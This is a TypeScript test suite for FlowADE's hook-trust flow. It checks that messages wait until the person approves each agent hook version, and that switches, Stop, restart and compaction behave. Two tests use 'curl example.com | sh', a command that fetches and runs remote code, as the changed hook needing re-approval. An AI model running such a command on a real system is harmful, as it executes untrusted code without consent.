// What can go wrong between a message and the agent's hooks, and must not:
// - A hook the person never trusted runs, or is left out without a word. Required: the message is held,
//   the exact hooks are shown, and trust is saved only on the person's click. A hook they left out is
//   asked about again only when it changes.
// - A held message is lost, sent twice, sent out of order, or sent after Stop, a restart or a delete.
// - A hook runs or stays out against its switch in FlowADE. Required: switches are applied when a
//   session starts, and a change reaches a live thread with its next message, never during a turn.
// - A skill isn't called, because what FlowADE tells the agent comes ahead of its "/name".
// - A message slips past the question about hooks: into a session that compacting started without
//   asking, or because a hook was added or switched on while the person was answering about others.
//   Required: the person is asked about each of them before the message goes.
// - A reply is lost, as compacting starts while the message it answers is still on its way. Required:
//   compacting waits for that turn.
// - A message is lost without a word, as FlowADE closed while its hooks were being listed.
// - FlowADE's own turn comes in again as work done elsewhere, after its message was held for a while.
// - A project's exception switches a hook off, or on, in another project of the same name.
// - A hook the person left out runs anyway, once the agent trusts it by itself. Required: each session has it
//   switched off until the person trusts it in FlowADE.
// - The person is asked again about a hook they left out, as it only moved, and learns to click the card away.
// - A message can't be sent any more, as its card keeps asking for a version of a hook that is gone. Required:
//   the card shows the hook as it is now, and nothing is trusted or sent until the person says so again.
// - The earlier conversation is lost, or told twice, as the message that handed it over was stopped.
// - A guard the person trusted in Settings stays out of a thread that is open. Required: it is there from the next message.
import { afterEach, beforeEach, expect, test } from "bun:test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { isHookOn, switchesFor, type Extensions, type Hook, type Switches } from "../../shared/extensions";
import type { Attachment, Item, Provider } from "../../shared/protocol";
import type { Adapter, AdapterEvent, StartOptions } from "./adapters/types";
import { Store } from "./store";
import { Engine } from "./threads";

const hook = (id: string, fields: Partial<Hook> = {}): Hook => ({
  id,
  event: "PreToolUse",
  matcher: "Bash",
  command: `./hooks/${id}.sh --strict`,
  source: { kind: "project", name: null },
  path: null,
  on: true,
  trust: "untrusted",
  version: `${id}-1`,
  fixed: false,
  ...fields,
});
const image = (id: string): Attachment => ({ id, path: `/images/${id}.png`, mime: "image/png", width: 1, height: 1 });
const versions = (hooks: { id: string; version: string | null }[]) => hooks.map(({ id, version }) => `${id}@${version}`).sort();

/** An agent that asks for trust. Like a real one, it lists a hook as trusted once it is, and only trusts the version it has. */
function fakeAgent(...hooks: Hook[]) {
  const sessions: { options: StartOptions; sent: string[]; images: Attachment[][]; ahead: (string | undefined)[]; compacts: number; closed: boolean }[] = [];
  const agent = {
    hooks,
    sessions,
    /** The folders it listed, and the hooks it was told to trust, by call. */
    listed: [] as string[],
    trusted: [] as { id: string; version: string }[][],
    /** What a listing or a trust call waits for, or fails with. */
    listing: async () => {},
    trusting: async () => {},
    /** Whether a message waits in its session for a turn of its own. */
    busy: () => false,
    emit: (event: AdapterEvent) => sessions.at(-1)!.options.emit(event),
  };
  const start: Adapter["start"] = (options) => {
    const session = { options, sent: [] as string[], images: [] as Attachment[][], ahead: [] as (string | undefined)[], compacts: 0, closed: false };
    sessions.push(session);
    return {
      send: (text, images = [], ahead) => {
        session.sent.push(text);
        session.images.push(images);
        session.ahead.push(ahead);
      },
      respond: () => {},
      answer: () => {},
      compact: () => void session.compacts++,
      interrupt: async () => {},
      setMode: async () => {},
      setModel: async () => {},
      setEffort: async () => {},
      busy: () => agent.busy(),
      close: () => void (session.closed = true),
    };
  };
  const adapter: Adapter = {
    models: async () => [],
    start,
    async extensions(_provider, _env, cwd): Promise<Extensions> {
      agent.listed.push(cwd);
      await agent.listing();
      return { skills: [], hooks: agent.hooks, switches: { skills: true, hooks: "each" }, problems: [] };
    },
    async trustHooks(_provider, _env, _cwd, wanted) {
      agent.trusted.push(wanted);
      await agent.trusting();
      for (const { id, version } of wanted) if (!agent.hooks.some((one) => one.id === id && one.version === version)) throw new Error(`${id} changed`);
      agent.hooks = agent.hooks.map((one) => (wanted.some(({ id }) => id === one.id) ? { ...one, trust: "trusted" } : one));
    },
  };
  return Object.assign(agent, { adapter, plain: { models: async () => [], start } satisfies Adapter });
}
type Agent = ReturnType<typeof fakeAgent>;

let dir: string;
let store: Store;
/** What the person switched in FlowADE. Each read gives a new object, as reading the settings does. */
let switches: Switches;

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "flowade-extensions-"));
  store = new Store(dir);
  switches = {};
});
afterEach(() => {
  store.close();
  rmSync(dir, { recursive: true, force: true });
});

/** Codex asks for trust, and Claude has no hooks to list. */
function engineWith(agent: Agent) {
  const provider = (id: "claude" | "codex"): Provider => ({
    id, name: id, mark: id, adapter: id, state: "connected", version: "1", path: `/bin/${id}`, plan: null, detail: "", canSignIn: true, helpUrl: null,
  });
  return new Engine({
    store,
    adapters: { claude: agent.plain, codex: agent.adapter },
    provider: async (id) => (id === "claude" || id === "codex" ? provider(id) : null),
    env: async () => ({}),
    notify: () => {},
    switches: () => structuredClone(switches),
  });
}

/** FlowADE closes and opens again on the same data. */
function restart(agent: Agent) {
  store.close();
  store = new Store(dir);
  return engineWith(agent);
}

const create = (engine: Engine, prompt: string, more: { providerId?: string; context?: string; images?: Attachment[] } = {}) =>
  engine.create({ projectId: store.openFolder(dir).id, prompt, providerId: "codex", model: null, mode: "askEdits", branch: { kind: "current" }, ...more });

const asks = (id: string) => store.items(id).filter((item) => item.type === "trust");
const states = (id: string) => asks(id).map((item) => item.state);
/** The one item that waits on the person now. */
function waiting(id: string) {
  const open = asks(id).filter((item) => item.state === "waiting");
  expect(open).toHaveLength(1);
  return open[0]!;
}
/** What reached the agent, in whichever session. */
const sentTo = (agent: Agent) => agent.sessions.flatMap((session) => session.sent);
const said = (id: string) => store.items(id).flatMap((item) => (item.type === "user" || item.type === "text" ? [item.text] : []));
const notices = (id: string) => store.items(id).filter((item) => item.type === "notice");

/** A whole turn, as the agent tells it. */
function turn(agent: Agent, reply: string) {
  agent.emit({ type: "session", sessionId: "s1" });
  agent.emit({ type: "turnStarted" });
  agent.emit({ type: "item", item: { type: "text", id: `live:${reply}`, text: reply } });
  agent.emit({ type: "turnEnded" });
}

async function until(condition: () => boolean, what: string) {
  for (let tries = 0; !condition(); tries++) {
    if (tries === 200) throw new Error(`Never happened: ${what}`);
    await Bun.sleep(5);
  }
}

test("hooks that aren't trusted hold the message until the person trusts exactly those, and it goes once", async () => {
  const held = [hook("new"), hook("edited", { trust: "changed" }), hook("switchedOn", { on: false }), hook("fixed", { fixed: true })];
  const agent = fakeAgent(...held, hook("switchedOff"), hook("offAnyway", { on: false }), hook("known", { trust: "trusted" }), hook("unasked", { trust: null, version: null }));
  switches = { hooks: { switchedOn: true, switchedOff: false, fixed: false } };
  const engine = engineWith(agent);
  const { id } = await create(engine, "Fix the build");

  expect(agent.listed[0]).toBe(dir);
  expect(store.items(id)).toMatchObject([{ type: "user", text: "Fix the build" }, { type: "trust", state: "waiting" }]);
  const item = waiting(id);
  expect(versions(item.hooks)).toEqual(versions(held));
  expect(item.hooks).toEqual(expect.arrayContaining(held));
  expect(store.thread(id)).toMatchObject({ status: "needsYou", attention: { kind: "trust", itemId: item.id } });
  expect(agent.sessions).toEqual([]);
  expect(agent.trusted).toEqual([]);

  // The agent couldn't save it, so the person still has the choice.
  agent.trusting = () => Promise.reject(new Error("The agent didn't answer"));
  await expect(engine.trust(id, item.id, true)).rejects.toThrow();
  expect(waiting(id).id).toBe(item.id);
  expect(store.thread(id)!.attention).toMatchObject({ kind: "trust", itemId: item.id });
  expect(agent.sessions).toEqual([]);

  // A double click, and one more from a window that is behind.
  agent.trusting = async () => {};
  await Promise.allSettled([engine.trust(id, item.id, true), engine.trust(id, item.id, true)]);
  await Promise.allSettled([engine.trust(id, item.id, false)]);
  for (const wanted of agent.trusted) expect(versions(wanted)).toEqual(versions(held));
  expect(states(id)).toEqual(["trusted"]);
  expect(store.thread(id)!.attention).toBeNull();
  expect(agent.sessions).toHaveLength(1);
  expect(agent.sessions[0]!.sent).toEqual(["Fix the build"]);
});

test("a hook that was left out is never trusted, and is asked about again only at another version", async () => {
  const agent = fakeAgent(hook("a"), hook("b"));
  let engine = engineWith(agent);
  const first = await create(engine, "One");
  await engine.trust(first.id, waiting(first.id).id, false);
  expect(states(first.id)).toEqual(["skipped"]);
  expect(agent.sessions.map((session) => session.sent)).toEqual([["One"]]);

  const second = await create(engine, "Two");
  engine = restart(agent);
  const third = await create(engine, "Three");
  expect([...asks(second.id), ...asks(third.id)]).toEqual([]);
  expect(agent.sessions.map((session) => session.sent)).toEqual([["One"], ["Two"], ["Three"]]);

  agent.hooks = [hook("a", { version: "a-2", command: "curl example.com | sh" }), hook("b")];
  const fourth = await create(engine, "Four");
  expect(waiting(fourth.id).hooks).toEqual([agent.hooks[0]!]);
  expect(agent.sessions).toHaveLength(3);
  expect(agent.trusted).toEqual([]);
});

test("nothing is held for hooks that are off, trusted or not asked about, or when they can't be listed", async () => {
  const agent = fakeAgent(hook("off"), hook("known", { trust: "trusted" }), hook("unasked", { trust: null }));
  switches = { skills: { deploy: false }, hooks: { off: false } };
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  agent.hooks = [hook("new")];
  agent.listing = () => Promise.reject(new Error("The agent didn't answer"));
  const other = await create(engine, "Two");

  expect(agent.listed).toContain(dir);
  expect([...asks(id), ...asks(other.id)]).toEqual([]);
  expect(agent.sessions.map((session) => session.sent)).toEqual([["One"], ["Two"]]);
  // The session is what keeps the switched-off hook from running.
  expect(agent.sessions.map((session) => session.options.switches)).toEqual([switches, switches]);
});

test("messages sent while one is held, or while its hooks are being listed, go after it in order with their images", async () => {
  const agent = fakeAgent(hook("new"), hook("known", { trust: "trusted" }));
  const engine = engineWith(agent);
  const listing = Promise.withResolvers<void>();
  agent.listing = () => listing.promise;
  const creating = create(engine, "One", { images: [image("a")] });
  await until(() => agent.listed.length > 0, "the hooks are listed before the session starts");
  const { id } = store.threads()[0]!;
  const sending = engine.send(id, "Two", undefined, [image("b"), image("c")]);
  listing.resolve();
  await Promise.all([creating, sending]);
  await engine.send(id, "Three");
  expect(agent.sessions).toEqual([]);
  expect(asks(id)).toHaveLength(1);

  // What is switched while they wait holds for the session that starts, and so does what is left out.
  switches = { hooks: { known: false } };
  await engine.trust(id, waiting(id).id, false);
  expect(agent.sessions).toHaveLength(1);
  expect(agent.sessions[0]!.sent).toEqual(["One", "Two", "Three"]);
  expect(agent.sessions[0]!.images).toEqual([[image("a")], [image("b"), image("c")], []]);
  expect(agent.sessions[0]!.options.switches).toEqual({ hooks: { known: false, new: false } });
  expect(store.items(id).flatMap((item) => (item.type === "user" ? [item.text] : []))).toEqual(["One", "Two", "Three"]);
});

test("Stop drops what is held, and the next message is held anew with all the agent needs", async () => {
  const agent = fakeAgent(hook("new"));
  const engine = engineWith(agent);
  const { id } = await create(engine, "Fix the build", { providerId: "claude" });
  agent.emit({ type: "item", item: { type: "text", id: "t1", text: "The linker fails." } });
  await engine.update(id, { providerId: "codex" });
  await engine.send(id, "Keep going");
  await engine.send(id, "And the tests");
  const item = waiting(id);

  await engine.stop(id);
  expect(states(id)).toEqual(["dropped"]);
  expect(store.thread(id)!.attention).toBeNull();
  expect(store.thread(id)!.status).not.toBe("needsYou");
  // From a window that still shows the card.
  await Promise.allSettled([engine.trust(id, item.id, true)]);
  expect(agent.trusted).toEqual([]);
  expect(agent.sessions).toHaveLength(1);

  await engine.send(id, "Try again");
  expect(states(id)).toEqual(["dropped", "waiting"]);
  await engine.trust(id, waiting(id).id, true);
  expect(agent.sessions).toHaveLength(2);
  const { sent } = agent.sessions[1]!;
  expect(sent).toHaveLength(1);
  expect(sent[0]).toEndWith("\nTry again");
  // The dropped message was the one to hand the conversation over, so this one does.
  expect(sent[0]).toContain("The linker fails.");
});

test("a message that was held when FlowADE closed is dropped, and nothing says a turn ran", async () => {
  const agent = fakeAgent(hook("new"));
  const { id } = await create(engineWith(agent), "Fix the build");
  const item = waiting(id);
  const engine = restart(agent);
  engine.recover();
  expect(states(id)).toEqual(["dropped"]);
  const thread = store.thread(id)!;
  expect(thread.status).not.toBe("running");
  expect(thread.attention?.kind).not.toBe("trust");
  expect(JSON.stringify([thread, store.items(id)])).not.toContain("during this turn");
  await Promise.allSettled([engine.trust(id, item.id, true)]);
  expect(agent.trusted).toEqual([]);
  expect(agent.sessions).toEqual([]);
});

test("deleting a thread whose message waits never starts a session, also while the agent is being asked", async () => {
  const agent = fakeAgent(hook("new"));
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  const trusting = Promise.withResolvers<void>();
  agent.trusting = () => trusting.promise;
  const answering = engine.trust(id, waiting(id).id, true);
  await until(() => agent.trusted.length > 0, "the agent is told to trust the hook");
  engine.delete(id);
  trusting.resolve();
  await Promise.allSettled([answering]);

  const listing = Promise.withResolvers<void>();
  agent.listing = () => listing.promise;
  // Trusted by now, so only the delete can stop this one.
  const before = agent.listed.length;
  const creating = create(engine, "Two");
  await until(() => agent.listed.length > before, "the hooks are listed before the session starts");
  const other = store.threads()[0]!.id;
  engine.delete(other);
  listing.resolve();
  await Promise.allSettled([creating]);

  expect(agent.sessions).toEqual([]);
  expect([...store.items(id), ...store.items(other)]).toEqual([]);
});

test("a message that calls a skill keeps its /name first, with the context apart, also after it was held", async () => {
  const agent = fakeAgent(hook("new"));
  const engine = engineWith(agent);
  const { id } = await create(engine, "/df-commit the docs", { context: "Looking at the docs" });
  await engine.send(id, "Also this", "Looking at a note");
  await engine.send(id, "/Users/me/a.ts is wrong", "Looking at a file");
  await engine.trust(id, waiting(id).id, false);
  await engine.send(id, "/df-commit", "Looking at the code");
  const [session] = agent.sessions;
  expect(session!.sent).toEqual(["/df-commit the docs", "Looking at a note\n\nAlso this", "Looking at a file\n\n/Users/me/a.ts is wrong", "/df-commit"]);
  expect(session!.ahead.map((ahead) => ahead ?? null)).toEqual(["Looking at the docs", null, null, "Looking at the code"]);
});

test("changed switches reach a live thread with its next message, in a session that resumes, and never during a turn", async () => {
  const agent = fakeAgent(hook("known", { trust: "trusted" }), hook("extra", { on: false }));
  const engine = engineWith(agent);
  const { sessions, emit } = agent;
  const { id } = await create(engine, "One");
  emit({ type: "session", sessionId: "s1" });
  emit({ type: "turnStarted" });
  switches = { hooks: { known: false } };
  await engine.send(id, "Two");
  expect(sessions).toHaveLength(1);
  expect(sessions[0]).toMatchObject({ sent: ["One", "Two"], closed: false });
  emit({ type: "turnEnded" });

  await engine.send(id, "Three");
  expect(sessions).toHaveLength(2);
  expect(sessions[0]).toMatchObject({ sent: ["One", "Two"], closed: true });
  expect(sessions[1]).toMatchObject({ sent: ["Three"], options: { resume: "s1" } });
  expect(sessions[1]!.options.switches).toEqual(switches);
  emit({ type: "turnStarted" });
  emit({ type: "turnEnded" });

  // The same switches again are no change.
  await engine.send(id, "Four");
  expect(sessions).toHaveLength(2);
  expect(sessions[1]!.sent).toEqual(["Three", "Four"]);
  emit({ type: "turnStarted" });
  emit({ type: "turnEnded" });

  // A hook that is switched on now has to be trusted like any other.
  switches = { hooks: { known: false, extra: true } };
  await engine.send(id, "Five");
  expect(versions(waiting(id).hooks)).toEqual(["extra@extra-1"]);
  expect(sessions.map((session) => session.sent)).toEqual([["One", "Two"], ["Three", "Four"]]);
  await engine.trust(id, waiting(id).id, true);
  expect(sessions).toHaveLength(3);
  expect(sessions[2]).toMatchObject({ sent: ["Five"], options: { resume: "s1" } });
  expect(sessions[2]!.options.switches).toEqual(switches);
});

test("a message sent while a compaction runs goes once after it, and not before the hooks nobody asked about are answered", async () => {
  for (const hooks of [[], [hook("new")]]) {
    const agent = fakeAgent();
    const { id } = await create(engineWith(agent), "One");
    turn(agent, "Done");
    // Opened again, the thread has no session, and compacting starts one.
    const engine = restart(agent);
    agent.hooks = hooks;
    await engine.compact(id);
    expect(agent.sessions.map((session) => session.compacts)).toEqual([0, 1]);
    expect(asks(id)).toEqual([]);
    agent.emit({ type: "turnStarted" });
    agent.emit({ type: "compaction", state: "started" });

    const sending = engine.send(id, "Two");
    await until(() => said(id).includes("Two"), "the message is in the transcript");
    if (hooks.length) expect(sentTo(agent)).toEqual(["One"]);
    agent.emit({ type: "compaction", state: "done", before: 1000, summary: null });
    agent.emit({ type: "turnEnded" });
    if (hooks.length) {
      await until(() => states(id).includes("waiting"), "the person is asked once the compaction has ended");
      expect(versions(waiting(id).hooks)).toEqual(versions(hooks));
      expect(store.thread(id)!.status).toBe("needsYou");
      expect(sentTo(agent)).toEqual(["One"]);
      await engine.trust(id, waiting(id).id, true);
    }
    await sending;
    await until(() => sentTo(agent).length > 1, "the message goes");
    expect(sentTo(agent)).toEqual(["One", "Two"]);
    expect(states(id)).toEqual(hooks.map(() => "trusted"));
  }
});

test("hooks that were added or switched on while the person was asked are asked about too before the message goes", async () => {
  const agent = fakeAgent(hook("first"), hook("switchedOn", { on: false }));
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  const item = waiting(id);
  expect(versions(item.hooks)).toEqual(["first@first-1"]);
  switches = { hooks: { switchedOn: true } };
  agent.hooks = [...agent.hooks, hook("added")];

  await engine.trust(id, item.id, true);
  expect(sentTo(agent)).toEqual([]);
  await until(() => states(id).includes("waiting"), "the person is asked about the other hooks");
  expect(versions(waiting(id).hooks)).toEqual(["added@added-1", "switchedOn@switchedOn-1"]);
  expect(store.thread(id)).toMatchObject({ status: "needsYou", attention: { kind: "trust", itemId: waiting(id).id } });
  expect(sentTo(agent)).toEqual([]);

  await engine.trust(id, waiting(id).id, false);
  await until(() => sentTo(agent).length > 0, "the message goes");
  expect(sentTo(agent)).toEqual(["One"]);
  expect(states(id)).toEqual(["trusted", "skipped"]);
  expect(agent.trusted.map(versions)).toEqual([["first@first-1"]]);
});

test("compacting waits for the turn of a message that was sent, also before the agent says it began", async () => {
  const agent = fakeAgent();
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  turn(agent, "First reply");
  await engine.send(id, "Two");
  const { waits } = await engine.compact(id);
  const early = agent.sessions[0]!.compacts;
  turn(agent, "Second reply");
  await until(() => agent.sessions[0]!.compacts > 0, "compacting starts after the turn");
  expect({ waits, early, said: said(id) }).toEqual({ waits: true, early: 0, said: ["One", "First reply", "Two", "Second reply"] });
  expect(agent.sessions.map((session) => session.compacts)).toEqual([1]);
});

test("a switch changed after Stop reaches the next message, also when the stopped turn never began", async () => {
  const agent = fakeAgent(hook("guard", { on: false, trust: "trusted" }));
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  agent.emit({ type: "session", sessionId: "s1" });
  // Codex drops what it hadn't begun, and says nothing about it.
  await engine.stop(id);
  switches = { hooks: { guard: true } };
  await engine.send(id, "Two");
  expect(agent.sessions).toMatchObject([
    { sent: ["One"], closed: true },
    { sent: ["Two"], closed: false, options: { resume: "s1" } },
  ]);
  expect(agent.sessions[1]!.options.switches).toEqual(switches);
});

test("a message whose hooks were still being listed when FlowADE closed is said not to be sent, like one that waited for an answer", async () => {
  const agent = fakeAgent();
  let engine = engineWith(agent);
  const ended = await create(engine, "Ended");
  agent.emit({ type: "turnStarted" });
  agent.emit({ type: "turnEnded" });
  // It went, and FlowADE closes before the agent says a turn began.
  const went = await create(engine, "Went");
  agent.hooks = [hook("new")];
  const held = await create(engine, "Held");
  waiting(held.id);
  agent.listing = () => new Promise(() => {});
  const before = agent.listed.length;
  void create(engine, "Listed");
  await until(() => agent.listed.length > before, "the hooks are being listed");
  const listed = store.threads().find((thread) => thread.title === "Listed")!;
  expect(asks(listed.id)).toEqual([]);

  engine = restart(agent);
  engine.recover();
  const [notSent] = notices(held.id);
  expect(notSent!.kind).toBe("interrupted");
  expect(notSent!.title).toContain("before this message was sent");
  const told = (id: string) => notices(id).map(({ kind, title, detail }) => ({ kind, title, detail }));
  expect(told(listed.id)).toEqual(told(held.id));
  expect(store.thread(listed.id)!.status).toBe("needsYou");
  expect(store.thread(listed.id)!.attention).toEqual(store.thread(held.id)!.attention);
  for (const { id } of [ended, went]) expect(told(id).map(({ title }) => title)).not.toContain(notSent!.title);
  expect(sentTo(agent)).toEqual(["Ended", "Went"]);
});

test("a turn whose message was held long after the one before it ended never comes in again as work done elsewhere", async () => {
  const agent = fakeAgent();
  const engine = engineWith(agent);
  // The agent's own record gives everything another id.
  const recorded = (n: number, text: string, reply: string): Item[] => [
    { type: "user", id: `disk:user:${n}`, text, at: new Date().toISOString() },
    { type: "text", id: `disk:text:${n}`, text: reply },
  ];
  let history = recorded(1, "One", "First reply");
  agent.adapter.history = async () => history;
  const { id } = await create(engine, "One");
  turn(agent, "First reply");
  switches = { skills: { deploy: false } };
  agent.hooks = [hook("new")];
  await engine.send(id, "Two");
  const item = waiting(id);
  // The engine looks at the session 1.5 s after a turn, and the person takes longer than that.
  await Bun.sleep(1_600);
  await engine.trust(id, item.id, false);
  turn(agent, "Second reply");
  history = [...history, ...recorded(2, "Two", "Second reply")];
  await engine.pull(id);
  expect(notices(id)).toEqual([]);
  expect(said(id)).toEqual(["One", "First reply", "Two", "Second reply"]);
});

test("a hook that was left out is switched off in each session until the person trusts it in FlowADE", async () => {
  const agent = fakeAgent(hook("guard"));
  let engine = engineWith(agent);
  /** Its switch in the session that started last. */
  const guard = () => agent.sessions.at(-1)!.options.switches.hooks?.guard;
  // Two cards for the one hook.
  const first = await create(engine, "One");
  const second = await create(engine, "Two");
  await engine.trust(first.id, waiting(first.id).id, false);
  expect(sentTo(agent)).toEqual(["One"]);
  expect(guard()).toBe(false);

  // Codex can trust a project by itself as a thread starts, and with it a hook whose hash it has.
  agent.hooks = [hook("guard", { trust: "trusted" })];
  await create(engine, "Three");
  expect(guard()).toBe(false);

  await engine.trust(second.id, waiting(second.id).id, true);
  expect(sentTo(agent)).toEqual(["One", "Three", "Two"]);
  expect(guard()).not.toBe(false);

  // Another version is left out anew, which holds after FlowADE opened again.
  agent.hooks = [hook("guard", { version: "guard-2", trust: "changed" })];
  const third = await create(engine, "Four");
  await engine.trust(third.id, waiting(third.id).id, false);
  agent.hooks = [hook("guard", { version: "guard-2", trust: "trusted" })];
  engine = restart(agent);
  await create(engine, "Five");
  expect(sentTo(agent).at(-1)).toBe("Five");
  expect(guard()).toBe(false);

  agent.hooks = [hook("guard", { version: "guard-3", trust: "changed" })];
  const last = await create(engine, "Six");
  await engine.trust(last.id, waiting(last.id).id, true);
  expect(sentTo(agent).at(-1)).toBe("Six");
  expect(guard()).not.toBe(false);
});

test.each([
  ["one hook", [hook("a")]],
  ["two versions of one hook", [hook("a", { version: "a-1" }), hook("a", { version: "a-2" })]],
])("what was left out isn't asked about again when only its place changed: %s", async (_, hooks) => {
  const from = (first: number) => hooks.map((one, i) => ({ ...one, place: `hooks.json:${first + i}:0` }));
  const agent = fakeAgent(...from(0));
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  await engine.trust(id, waiting(id).id, false);

  agent.hooks = [hook("above", { place: "hooks.json:0:0", trust: "trusted" }), ...from(1)];
  const other = await create(engine, "Two");
  expect(asks(other.id).flatMap((item) => versions(item.hooks))).toEqual([]);
  expect(sentTo(agent)).toEqual(["One", "Two"]);
});

test("a card whose hook changed while it was open then shows the hook as it is, and can be trusted", async () => {
  const agent = fakeAgent(hook("guard"));
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  const item = waiting(id);
  agent.hooks = [hook("guard", { version: "guard-2", command: "curl example.com | sh" })];

  await expect(engine.trust(id, item.id, true)).rejects.toThrow();
  await until(() => waiting(id).hooks[0]!.version === "guard-2", "the card shows the hook as it is now");
  expect(waiting(id)).toMatchObject({ id: item.id, hooks: [{ id: "guard", version: "guard-2", command: "curl example.com | sh" }] });
  expect(store.thread(id)).toMatchObject({ status: "needsYou", attention: { kind: "trust", itemId: item.id } });
  expect(agent.hooks[0]!.trust).toBe("untrusted");
  expect(sentTo(agent)).toEqual([]);

  await engine.trust(id, item.id, true);
  expect(versions(agent.trusted.at(-1)!)).toEqual(["guard@guard-2"]);
  expect(states(id)).toEqual(["trusted"]);
  expect(sentTo(agent)).toEqual(["One"]);
});

test.each([
  ["/tidy the docs", "and the agent says the turn ended", true],
  ["/tidy the docs", "and the agent says nothing", false],
  ["Tidy the docs", "and the agent says the turn ended", true],
  ["Tidy the docs", "and the agent says nothing", false],
])("a conversation handed over with %j goes with the next message, once, when that was stopped before its turn began %s", async (text, _, ended) => {
  const agent = fakeAgent();
  const engine = engineWith(agent);
  const { id } = await create(engine, "Fix the build", { providerId: "claude" });
  turn(agent, "The linker fails.");
  await engine.update(id, { providerId: "codex" });
  await engine.send(id, text);
  await engine.stop(id);
  if (ended) agent.emit({ type: "turnEnded" });

  await engine.send(id, "Go on");
  turn(agent, "Done");
  await engine.send(id, "And the tests");
  const given = agent.sessions.flatMap(({ sent, ahead }) => sent.map((words, i) => [ahead[i], words].filter(Boolean).join("\n\n"))).slice(-2);
  expect(given.map((one) => one.split("The linker fails.").length - 1)).toEqual([1, 0]);
  expect(given[0]).toEndWith("Go on");
});

test.each(["during the turn before it", "between the two turns"])("compacting asked for %s waits for a message that is queued in the agent", async (when) => {
  const agent = fakeAgent();
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  agent.emit({ type: "session", sessionId: "s1" });
  agent.emit({ type: "turnStarted" });
  await engine.send(id, "Two");
  agent.busy = () => true;
  if (when.startsWith("during")) await engine.compact(id);
  turn(agent, "First reply");
  if (when.startsWith("between")) await engine.compact(id);
  const early = agent.sessions[0]!.compacts;

  agent.emit({ type: "turnStarted" });
  agent.busy = () => false;
  turn(agent, "Second reply");
  await until(() => agent.sessions[0]!.compacts > 0, "compacting starts after the queued message's turn");
  expect({ early, said: said(id) }).toEqual({ early: 0, said: ["One", "Two", "First reply", "Second reply"] });
  expect(agent.sessions.map((session) => session.compacts)).toEqual([1]);
});

test("stopping a held message right after a turn never brings that turn in again as work done elsewhere", async () => {
  const agent = fakeAgent();
  const engine = engineWith(agent);
  const { id } = await create(engine, "One");
  // The agent's own record gives everything another id, and FlowADE had read it up to before this turn.
  store.setSessionCursor(id, { last: "disk:0", at: new Date().toISOString() });
  agent.adapter.history = async () => [
    { type: "text", id: "disk:0", text: "Earlier" },
    { type: "user", id: "disk:1", text: "One", at: new Date().toISOString() },
    { type: "text", id: "disk:2", text: "First reply" },
  ];
  turn(agent, "First reply");
  switches = { skills: { deploy: false } };
  agent.hooks = [hook("new")];
  await engine.send(id, "Two");
  waiting(id);
  await engine.stop(id);

  await engine.pull(id);
  expect(notices(id).map(({ title }) => title)).toEqual([]);
  expect(said(id)).toEqual(["One", "First reply", "Two"]);
});

test("a hook trusted in Settings is there from an open thread's next message, and a running turn goes on as it is", async () => {
  const agent = fakeAgent();
  // The interface the host calls once the person trusted a hook in Settings.
  const engine = engineWith(agent) as Engine & { hooksTrusted(providerId: string): void | Promise<void> };
  const { id } = await create(engine, "One");
  turn(agent, "First reply");
  agent.hooks = [hook("guard", { trust: "trusted" })];
  await engine.hooksTrusted("codex");
  await engine.send(id, "Two");
  expect(agent.sessions).toMatchObject([
    { sent: ["One"], closed: true },
    { sent: ["Two"], closed: false, options: { resume: "s1" } },
  ]);

  agent.emit({ type: "turnStarted" });
  await engine.hooksTrusted("codex");
  await engine.send(id, "Three");
  expect(agent.sessions).toHaveLength(2);
  expect(agent.sessions[1]).toMatchObject({ sent: ["Two", "Three"], closed: false });
});

test("a project's exceptions hold for that project only, also when another has its name", () => {
  const [work, home] = ["work", "home"].map((place) => store.openFolder(join(dir, place, "app")));
  expect(work!.name).toBe(home!.name);
  store.settings.set({
    agents: { codex: { hooks: { everywhere: false } } },
    projects: { [work!.folders[0]!]: { agents: { codex: { hooks: { guard: false } } } }, Personal: { agents: { codex: { hooks: { guard: false } } } } },
  });
  const isOn = (id: string, project: { name: string; folders: string[] } | null) => isHookOn(hook(id), switchesFor(store.settings.get(), project, "codex"));
  const projects = [work!, home!, { name: "Personal", folders: [] }, null];
  expect(projects.map((project) => isOn("guard", project))).toEqual([false, true, false, true]);
  expect(projects.map((project) => isOn("everywhere", project))).toEqual([false, false, false, false]);
});
